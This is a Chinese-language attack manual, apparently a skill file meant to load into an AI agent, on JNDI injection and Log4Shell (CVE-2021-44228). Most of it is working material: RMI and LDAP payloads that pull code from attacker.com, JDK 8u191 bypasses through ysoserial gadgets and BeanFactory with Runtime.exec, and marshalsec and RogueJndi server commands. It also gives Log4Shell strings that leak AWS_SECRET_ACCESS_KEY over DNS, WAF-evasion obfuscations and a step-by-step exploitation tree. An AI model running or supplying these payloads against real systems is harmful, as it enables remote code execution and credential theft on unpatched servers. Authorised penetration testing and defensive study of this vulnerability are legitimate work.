---
name: jndi-injection
description: >-
  JNDI 注入手册。当 Java 应用使用攻击者可控的名称执行 JNDI 查找时使用，尤其是通过 Log4j2、Spring 或任何到达 InitialContext.lookup() 的代码路径。
---

# SKILL：JNDI 注入 — 专家攻击手册

> **AI 加载指令**：专家级 JNDI 注入技术。涵盖 lookup 机制滥用、RMI/LDAP 类加载、JDK 版本限制、Log4Shell (CVE-2021-44228)、marshalsec 工具，以及 8u191 之后通过反序列化 gadget 的绕过。基础模型经常将 JNDI 注入与普通反序列化混淆——本文件阐明其独特的攻击面。

## 0. 相关路由

- [deserialization-insecure](../deserialization-insecure/SKILL.md) 当 JNDI 导致反序列化时（8u191 之后的绕过路径）
- [expression-language-injection](../expression-language-injection/SKILL.md) 当通过 SpEL 或 OGNL 表达式求值到达 JNDI sink 时

---

## 1. 核心机制

JNDI (Java Naming and Directory Interface) 提供统一的 API，用于从命名/目录服务（RMI、LDAP、DNS、CORBA）中查找对象。

**漏洞**：当 `InitialContext.lookup(USER_INPUT)` 接收到攻击者可控的 URL 时，JVM 会连接到攻击者的服务器并加载/执行任意代码。

```java
// Vulnerable code pattern:
String name = request.getParameter("resource");
Context ctx = new InitialContext();
Object obj = ctx.lookup(name);  // name = "ldap://attacker.com/Exploit"
```

---

## 2. 攻击向量

### RMI (远程方法调用)

```
rmi://attacker.com:1099/Exploit
```

攻击者运行 RMI 服务器，返回指向远程类的 `Reference` 对象：
```java
// Attacker's RMI server returns:
Reference ref = new Reference("Exploit", "Exploit", "http://attacker.com/");
// JVM downloads http://attacker.com/Exploit.class and instantiates it
```

### LDAP

```
ldap://attacker.com:1389/cn=Exploit
```

攻击者运行 LDAP 服务器，返回包含 `javaCodeBase`、`javaFactory` 或序列化对象属性的条目。

LDAP 比 RMI 更受青睐，因为 LDAP 的限制是后来才加入的（JDK 8u191 对比 RMI 的 8u121）。

### DNS（仅用于检测）

```
dns://attacker-dns-server/lookup-name
```

用于在不触发 RCE 的情况下确认 JNDI 注入——会触发对攻击者权威 NS 的 DNS 查询。

---

## 3. JDK 版本限制与绕过

| JDK 版本 | RMI 远程类 | LDAP 远程类 | 绕过 |
|---|---|---|---|
| < 8u121 | 是 | 是 | 直接类加载 |
| 8u121 – 8u190 | 否 (`trustURLCodebase=false`) | 是 | 使用 LDAP 向量 |
| >= 8u191 | 否 | 否 | 通过 LDAP 返回序列化 gadget 对象 |
| >= 8u191（替代方案） | 否 | 否 | `BeanFactory` + EL 注入 |

### 8u191 之后的绕过：LDAP → 序列化 Gadget

攻击者的 LDAP 服务器不在 `javaSerializedData` 属性中返回远程类 URL，而是返回一个**序列化的 Java 对象**。JVM 在本地对其进行反序列化——如果 classpath 上存在 gadget 链（例如 CommonsCollections），即可实现 RCE。

```bash
# ysoserial JRMPListener approach:
java -cp ysoserial.jar ysoserial.exploit.JRMPListener 1099 CommonsCollections1 "id"
# Then JNDI lookup points to: rmi://attacker:1099/whatever
```

### 8u191 之后的绕过：BeanFactory + EL

当 Tomcat 的 `BeanFactory` 位于 classpath 上时，LDAP 响应可以引用它作为工厂，并携带 EL 表达式：

```
javaClassName: javax.el.ELProcessor
javaFactory: org.apache.naming.factory.BeanFactory
forceString: x=eval
x: Runtime.getRuntime().exec("id")
```

---

## 4. 工具

### marshalsec — JNDI 引用服务器

```bash
# Start LDAP server serving a remote class:
java -cp marshalsec.jar marshalsec.jndi.LDAPRefServer "http://attacker.com/#Exploit" 1389

# Start RMI server:
java -cp marshalsec.jar marshalsec.jndi.RMIRefServer "http://attacker.com/#Exploit" 1099

# The #Exploit refers to Exploit.class hosted at http://attacker.com/Exploit.class
```

### JNDI-Injection-Exploit（一体化）

```bash
java -jar JNDI-Injection-Exploit.jar -C "command" -A attacker_ip
# Automatically starts RMI + LDAP servers with multiple bypass strategies
```

### Rogue JNDI

```bash
java -jar RogueJndi.jar --command "id" --hostname attacker.com
# Provides RMI, LDAP, and HTTP servers with auto-generated payloads
```

---

## 5. LOG4J2 — CVE-2021-44228 (LOG4SHELL)

### 机制

Log4j2 支持 **Lookups**——即在日志消息中求值的 `${...}` 表达式。`jndi` lookup 会触发 `InitialContext.lookup()`：

```
${jndi:ldap://attacker.com/x}
```

**任何被记录的字符串**只要包含此模式就会触发漏洞——User-Agent、表单字段、HTTP 请求头、URL 路径、错误消息。

### 检测 Payload

```text
${jndi:ldap://TOKEN.collab.net/a}
${jndi:dns://TOKEN.collab.net}
${jndi:rmi://TOKEN.collab.net/a}

# Exfiltrate environment info via DNS:
${jndi:ldap://${sys:java.version}.TOKEN.collab.net}
${jndi:ldap://${env:AWS_SECRET_ACCESS_KEY}.TOKEN.collab.net}
${jndi:ldap://${hostName}.TOKEN.collab.net}
```

### WAF 绕过变体

Log4j2 的 lookup 解析器非常灵活：

```text
${${lower:j}ndi:ldap://attacker.com/x}
${${upper:j}${upper:n}${upper:d}i:ldap://attacker.com/x}
${${::-j}${::-n}${::-d}${::-i}:ldap://attacker.com/x}
${j${::-n}di:ldap://attacker.com/x}
${jndi:l${lower:D}ap://attacker.com/x}
${${env:NaN:-j}ndi${env:NaN:-:}ldap://attacker.com/x}
```

### 分裂日志绕过（高级）

当 WAF 检测单个请求中成对的 `${jndi:...}` 时，将其拆分到两条日志记录中：

```text
# Request 1 (logged first):
X-Custom: ${jndi:ldap://attacker.com/
# Request 2 (logged second):
X-Custom: exploit}
```

如果应用在重新处理之前拼接了日志记录（例如聚合管道），那么合并后的 `${jndi:ldap://attacker.com/exploit}` 就会触发。

### 真实案例：Solr Log4Shell

```bash
# Confirm via DNSLog — Solr admin cores API:
GET /solr/admin/cores?action=${jndi:ldap://${sys:java.version}.TOKEN.dnslog.cn}
# DNS hit with Java version = confirmed Log4Shell in Solr
```

### 需要测试的注入点

```text
User-Agent          X-Forwarded-For       Referer
Accept-Language     X-Api-Version         Authorization
Cookie values       URL path segments     POST body fields
Search queries      File upload names     Form field names
GraphQL variables   SOAP/XML elements     JSON values
```

### 受影响版本

- Log4j2 2.0-beta9 至 2.14.1
- 2.15.0 中修复（部分），2.17.0 中完全修复
- Log4j 1.x **不受**影响（lookup 机制不同）

---

## 6. 其他 JNDI SINK（LOG4J 之外）

| 产品 / 框架 | Sink |
|---|---|
| Spring Framework | `JndiTemplate.lookup()` |
| Apache Solr | Config API、VelocityResponseWriter |
| Apache Druid | 各种配置端点 |
| VMware vCenter | 多个端点 |
| H2 Database Console | JNDI 连接字符串 |
| Fastjson | `@type` + `JdbcRowSetImpl.setDataSourceName()` |

---

## 7. 测试方法论

```
Suspected JNDI injection point?
├── Send DNS-only probe: ${jndi:dns://TOKEN.collab.net}
│   └── DNS hit? → Confirmed JNDI evaluation
│
├── Determine JDK version:
│   └── ${jndi:ldap://${sys:java.version}.TOKEN.collab.net}
│
├── JDK < 8u191?
│   ├── Start marshalsec LDAP server with remote class
│   └── ${jndi:ldap://attacker:1389/Exploit} → direct RCE
│
├── JDK >= 8u191?
│   ├── LDAP → serialized gadget (need gadget chain on classpath)
│   ├── BeanFactory + EL (need Tomcat on classpath)
│   └── JRMPListener via ysoserial
│
└── WAF blocking ${jndi:...}?
    └── Try obfuscation: ${${lower:j}ndi:...}
```

---

## 8. 快速参考

```text
# Safe confirmation (DNS only):
${jndi:dns://TOKEN.collab.net}

# LDAP RCE (JDK < 8u191):
${jndi:ldap://ATTACKER:1389/Exploit}

# Version exfiltration:
${jndi:ldap://${sys:java.version}.TOKEN.collab.net}

# Log4Shell with WAF bypass:
${${lower:j}ndi:${lower:l}dap://ATTACKER/x}

# Start LDAP reference server:
java -cp marshalsec.jar marshalsec.jndi.LDAPRefServer "http://ATTACKER/#Exploit" 1389

# Post-8u191 — ysoserial JRMP:
java -cp ysoserial.jar ysoserial.exploit.JRMPListener 1099 CommonsCollections1 "id"
```
